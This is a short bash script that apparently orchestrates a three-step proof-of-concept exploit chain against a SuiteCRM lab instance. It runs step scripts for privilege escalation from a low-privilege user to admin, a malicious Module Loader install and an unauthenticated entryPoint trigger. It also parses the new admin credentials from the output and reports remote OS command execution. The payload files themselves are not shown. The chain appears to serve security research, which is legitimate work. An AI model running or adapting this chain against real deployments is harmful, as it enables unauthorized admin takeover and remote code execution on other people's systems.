#!/usr/bin/env bash
# Full chain C: priv-esc (step 1) -> Module Loader install (step 2) -> unauthenticated RCE (step 3).
#
# Precondition: lab running at $SUITECRM_BASE with low-priv account $LOW_USER.
# NOTE: step 1 uses a DB-side password helper (lab-only) to let the demo log in
# as the freshly created admin. That is NOT an attacker capability; see README.
set -euo pipefail
# shellcheck source=lib.sh
source "$(dirname "$0")/lib.sh"
DIR="$(dirname "$0")"

echo "=== [1/3] privilege escalation: low-priv -> is_admin ==="
OUT=$(bash "$DIR/step-1-privesc.sh" 2>&1)
echo "$OUT"
NEW_USER=$(echo "$OUT" | sed -n 's/.*credentials: \([^ ]*\) \/.*/\1/p' | tail -1)
NEW_PASS=$(echo "$OUT" | sed -n 's/.*credentials: [^ ]* \/ \(.*\)/\1/p' | tail -1)
[ -n "$NEW_USER" ] && [ -n "$NEW_PASS" ] || { echo "FAIL: could not parse credentials"; exit 1; }
export NEW_USER NEW_PASS

echo "=== [2/3] Module Loader install ==="
bash "$DIR/step-2-install.sh"

echo "=== [3/3] unauthenticated entryPoint ==="
bash "$DIR/step-3-unauth-trigger.sh"

echo
echo "SUCCESS: chain C — low-priv -> admin -> install -> unauthenticated OS command"
